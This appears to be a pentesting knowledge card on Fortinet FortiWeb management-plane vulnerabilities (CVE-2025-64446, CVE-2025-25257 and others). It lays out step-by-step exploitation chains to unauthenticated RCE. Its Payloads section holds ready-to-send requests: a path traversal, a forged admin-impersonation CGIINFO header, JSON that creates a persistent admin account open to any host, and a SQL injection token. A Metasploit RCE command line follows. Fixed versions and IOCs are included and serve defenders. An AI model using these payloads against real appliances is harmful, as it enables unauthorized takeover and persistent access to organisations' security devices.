# Fortinet FortiWeb Auth Bypass & Management-Plane CVEs

`network-services-pentesting/pentesting-web/fortinet-fortiweb.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/fortinet-fortiweb.md)

> FortiWeb WAF appliances expose a CGI dispatcher reachable via API-prefix path traversal plus a CGIINFO header that trusts attacker-supplied identity, giving unauthenticated admin impersonation (CVE-2025-64446) chainable to RCE, alongside several other pre/post-auth management-plane bugs.

## Fire when you see (fingerprints)
- FortiWeb management plane / login portal reachable over HTTP(S)
- CGI dispatcher path /cgi-bin/fwbcgi
- API prefixes /api/v2.0/cmdb/ or /api/v2.0/cmd/
- JSON responses with results.errcode field (errcode -56 = reached fwbcgi auth gate)
- WebSocket CLI endpoint /ws/cli/open (7.x/8.x) or HTTP CLI bridge /httpclirqst (6.x)
- /logincheck login endpoint
- Fabric Connector endpoint /api/fabric/device/status
- Version banners: 8.0.x, 7.6.x, 7.4.x, 7.2.x, 7.0.x, 6.4.x, 6.3.x


## Detection
- GET /api/v2.0/cmdb/system/admin/../../../../../cgi-bin/fwbcgi -> HTTP 200 = likely vulnerable, 403 = patched
- POST encoded-? variant /api/v2.0/cmdb/system/admin%3F/../../../../../cgi-bin/fwbcgi with {} body -> JSON errcode -56 = traversal succeeded, 403 = fixed
- Fabric Connector SQLi non-destructive time probe: Authorization: Bearer AAAAAA'/**/or/**/sleep(5)--/**/-' against /api/fabric/device/status (measure delay)
- Metasploit module performs a safe 403-vs-errcode-56 check first
- Fingerprint FortiCloud SSO login enabled (auto-on if appliance registered via GUI)


## Exploitation
- CVE-2025-64446 unauth admin: (1) traverse API prefix + ../ to /cgi-bin/fwbcgi; (2) send any valid JSON body ({}) to pass the permissive per-path inputcheck gate (gate skipped entirely if /var/log/inputcheck/<path>.json absent); (3) send CGIINFO: <base64(JSON)> header where JSON sets username/loginname/vdom/profname to impersonate built-in admin; (4) POST backend JSON to create a persistent local admin
- CVE-2025-25257 pre-auth Fabric Connector SQLi: get_fabric_user_by_token() uses Authorization: Bearer <token> directly in SQL; Bearer %128s parsing means spaces terminate payload -> replace spaces with /**/ comments; escalate SQLi -> INTO OUTFILE file write -> python .pth loader or CGI dropper for RCE
- CVE-2025-58034 OS command injection in management plane (post-auth): execute commands through management CLI via /ws/cli/open (7.x/8.x) or /httpclirqst (6.x)
- CVE-2025-59719 FortiCloud SSO signature bypass: forge SAML SSO responses (improper signature verification) to log in as admin with no credentials when FortiCloud SSO login enabled
- CVE-2026-24858 FortiCloud SSO account-binding bypass: with any FortiCloud account + any registered Fortinet device, abuse FortiCloud SSO to log into other customers' devices where SSO admin login enabled


## Escalation
- Chain CVE-2025-64446 (unauth admin create) + /logincheck login + CVE-2025-58034 (CLI command injection) -> unauthenticated OS-level RCE
- SQLi (CVE-2025-25257) -> file write -> code execution
- Persistent admin user creation for long-term access (observed in-the-wild)


## Bypasses
- API-prefix path traversal reaches internal CGI protected pages
- Encoded ? (%3F) in path exploits normalizer differences
- inputcheck gate fail-open when per-path JSON config file absent; otherwise any valid JSON ({}) passes
- SQLi space-termination bypassed with /**/ comment separators


## Payloads
```
GET /api/v2.0/cmdb/system/admin/../../../../../cgi-bin/fwbcgi HTTP/1.1
/api/v2.0/cmdb/system/admin%3F/../../../../../cgi-bin/fwbcgi (POST {})
CGIINFO: eyJ1c2VybmFtZSI6ICJhZG1pbiIsICJwcm9mbmFtZSI6ICJwcm9mX2FkbWluIiwgInZkb20iOiAicm9vdCIsICJsb2dpbm5hbWUiOiAiYWRtaW4ifQ==
{"username":"admin","profname":"prof_admin","vdom":"root","loginname":"admin"}
POST data creating admin: {"data":{"name":"watchTowr","access-profile":"prof_admin","trusthostv4":"0.0.0.0/0","type":"local-user","password":"P@ssw0rd!"}}
Authorization: Bearer AAAAAA'/**/or/**/sleep(5)--/**/-'
```


## Tools
- curl
- Metasploit: exploit/linux/http/fortinet_fortiweb_rce (msfconsole -q -x 'use exploit/linux/http/fortinet_fortiweb_rce; set RHOSTS <t>; set LHOST <l>; check; run')
- base64


## Notes
- Fixed builds for CVE-2025-64446: 8.0.2, 7.6.5, 7.4.10, 7.2.12, 7.0.12; 6.4<=6.4.3 and 6.3<=6.3.23 impacted
- FortiCloud temporarily disabled SSO server-side 2026-01-26, re-enabled 2026-01-27 blocking vulnerable clients
- Backend artifacts: per-path files under /var/log/inputcheck/; files in /data/lib/python*/site-packages/ or /data/var/waf/html/ROOT/cgi-bin/ indicate SQLi RCE
- Detection IOCs: unexpected local admin creation, /logincheck immediately followed by /ws/cli/open or /httpclirqst


## Related
- pentesting-mysql.md (INTO OUTFILE -> python .pth RCE)
- SAML signature verification attacks
- path traversal / proxy normalization bypass
